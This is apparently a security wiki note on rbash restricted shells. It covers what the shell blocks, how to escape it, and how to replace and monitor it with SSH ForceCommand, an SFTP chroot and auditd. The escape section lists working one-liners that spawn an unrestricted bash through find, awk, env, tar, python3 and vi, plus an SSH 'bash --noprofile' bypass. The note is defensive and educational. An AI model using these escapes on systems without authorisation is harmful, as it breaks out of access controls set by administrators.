---
title: "Restricted Shells"
created: 2026-12-25
updated: 2026-12-25
type: technique
tags: [technique, shells, linux, bypass, hardening]
---

# Restricted Shells

Some accounts should be able to do only a few things: a kiosk, a backup job, a student in a course. One way is a shell with a few functions switched off, such as `rbash`.

It looks like a lock and is closer to a sign on the door. The shell restricts **itself**, not the programs it starts. As soon as one of them can start another program, the restriction is gone.

This note shows what `rbash` really blocks, how a tester finds the way out, and what to use instead. Everything ran with Bash 5.2 on Ubuntu 24.04.

---

## Am I in One?

```bash
echo $0 $SHELL           # rbash, rksh, rzsh, lshell ...
echo $-                  # an "r" in it means restricted: hrBs
cd /tmp                  # rbash: cd: restricted
echo $PATH               # often one short directory
```

`rbash` is the normal Bash under another name, or started with `-r`. It then refuses:

| Blocked | Message |
|---------|---------|
| `cd` | `cd: restricted` |
| A command with `/` in its name | `/bin/ls: restricted: cannot specify '/' in command names` |
| Changing `PATH`, `SHELL`, `ENV`, `BASH_ENV`, `HISTFILE` | `PATH: readonly variable` |
| Writing with `>`, `>>`, `>&` | `f: restricted: cannot redirect output` |
| `exec` | `exec: restricted` |
| `source` and `hash -p` with a `/` | `restricted` |

What it does **not** block: reading files that the account may read, and everything the allowed programs do.

---

## Look Around First

Most ordinary commands are missing. Bash has replacements built in:

| Instead of | Use |
|------------|-----|
| `ls` | `echo *` or `printf '%s\n' .*` |
| `cat file` | `while read -r l; do echo "$l"; done < file`. Reading with `<` is allowed |
| `which` | `compgen -c` lists every command you can start |
| `env` | `declare -x` |

The list from `compgen -c` is the interesting part: **every program on it is a possible way out**.

---

## The Way Out

![rbash blocks cd and paths. The allowed program find starts a normal bash, and that one has no restrictions.](../Attachments/figures/restricted-shell-escape.svg)

The lab account had `awk`, `env`, `find`, `less`, `ssh`, `tar`, `tee`, `vi` and `python3` in its `PATH`, a list that looks harmless. All of these but `tee` ended in a normal shell:

| Program | Command |
|---------|---------|
| `find` | `find . -maxdepth 0 -exec /bin/bash \;` |
| `awk` | `awk 'BEGIN {system("/bin/bash")}'` |
| `env` | `env /bin/bash` |
| `tar` | `tar -cf /dev/null . --checkpoint=1 --checkpoint-action=exec=/bin/bash` |
| `python3` | `python3 -c 'import os; os.system("/bin/bash")'` |
| `vi` | `:set shell=/bin/bash`, then `:shell` |
| `tee` | Doesn't start anything, but writes files: `echo text \| tee /tmp/file` |

[GTFOBins](https://gtfobins.org/) lists many more, sorted by program.

Two details:

- **`vi` needs the first line.** It starts commands with the shell from `$SHELL`, and that is `rbash` again: `cd: restricted`. The same is true for `less` (`!command`) and for `ssh -o ProxyCommand=...`: both start `$SHELL`, so they were no way out here.
- **The new shell still has the short `PATH`.** Set it first: `export PATH=/usr/local/bin:/usr/bin:/bin`.

### Over SSH, Before the Restriction Starts

Often the restriction isn't in the shell alone but in its `PATH`, which is set in `.bash_profile`. Bash reads that file only for a **login shell**. A command given to `ssh` starts a shell that isn't one:

```bash
$ ssh kiosk@192.0.2.45 'cd /tmp'
rbash: line 1: cd: restricted

$ ssh kiosk@192.0.2.45 'echo $PATH'
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

$ ssh kiosk@192.0.2.45 'bash --noprofile -c "cd /tmp; pwd"'
/tmp
```

The restriction for `cd` was there, but the short `PATH` was not, so `bash` could be found by its name. For an interactive shell add `-t`.

### Other Things Worth a Look

- Is the directory of the allowed programs or the home directory writable? Then a file of your own can go there, for example by `scp`.
- Can the start files (`.bash_profile`, `.bashrc`) be replaced? A file that belongs to root doesn't help if the **directory** belongs to the user, see [[Linux Permissions]].
- Does another service of the same account give a shell, such as cron, a web application or a database?
- Is it a menu written as a script? Look for input that lands in a command, see [[Command Injection]].

---

## What to Use Instead

The Bash manual itself calls the restricted mode only one part of a useful restricted environment. Choose by what the account really needs:

| The account should | Use |
|--------------------|-----|
| Only run one or a few fixed commands | `ForceCommand` in the SSH server |
| Only move files | `internal-sftp` with `ChrootDirectory` |
| Do one task as another user | A `sudo` rule with the full command |
| Work in a real shell without harming the machine | A container or a virtual machine of its own |

### A Few Fixed Commands

```text
# /etc/ssh/sshd_config.d/kiosk.conf
Match User kiosk
    ForceCommand /usr/local/bin/menu
    PermitTTY no
    AllowTcpForwarding no
    X11Forwarding no
```

```bash
#!/bin/sh
# /usr/local/bin/menu
case "$SSH_ORIGINAL_COMMAND" in
  status) uptime -p ;;
  disk)   df -h / ;;
  *)      echo "allowed: status, disk"; exit 1 ;;
esac
```

The request of the user is only **compared**, never run. Tested with three attempts:

```text
ssh kiosk@host disk                → Filesystem   Size  Used Avail Use% ...
ssh kiosk@host 'bash --noprofile'  → allowed: status, disk
ssh kiosk@host 'disk; id'          → allowed: status, disk
```

`ForceCommand` runs through the login shell of the account. With `rbash` as that shell it fails, because the path contains a `/`. Give the account `/bin/sh` here. It never gets to use it.

### Only Files

```text
Match User kiosk
    ChrootDirectory /srv/drop
    ForceCommand internal-sftp
    AllowTcpForwarding no
```

`ssh kiosk@host id` answers `This service allows sftp connections only.`, and `/etc/passwd` doesn't exist inside. `/srv/drop` and every directory above it must belong to root and be writable only by root, or the SSH server refuses the login. Create a subdirectory for uploads.

### If It Has to Be rbash

- Put links to single harmless programs in a directory that belongs to root. No editors, pagers, interpreters, no `find`, `tar`, `env` or `ssh`. Check each one on GTFOBins.
- The home directory and all start files belong to root.
- Set `PATH` where SSH commands are caught too, not only in `.bash_profile`.
- Treat it as a help against mistakes, not as protection against an attacker.

---

## Detection

- A normal shell as a child of `find`, `awk`, `tar`, `vi` or `less` under an account that should have `rbash`. [[Auditing|auditd]] records every program start with its parent.
- `ssh` logins of such an account with a command instead of an interactive session.
- Many lines with `restricted` don't appear in any log. The shell only tells the user. So watch program starts, not the shell.

---

## Related Notes

- [[Shells and Listeners]] — the terminal functions a raw shell lacks
- [[Windows Shells]] — the Windows counterpart: Constrained Language Mode
- [[Sudo Exploitation]] — the same programs, the same trick, with sudo
- [[Linux Permissions]] — why the owner of the directory matters
- [[SSH Tunnels]] — why forwarding is switched off above

---

## References

- [Bash manual: The Restricted Shell](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [Bash manual: Startup Files](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html)
- [OpenBSD manual: sshd_config(5)](https://man.openbsd.org/sshd_config) — `ForceCommand`, `ChrootDirectory`, `Match`
- [GTFOBins](https://gtfobins.org/)
- [CWE-184: Incomplete List of Disallowed Inputs](https://cwe.mitre.org/data/definitions/184.html)
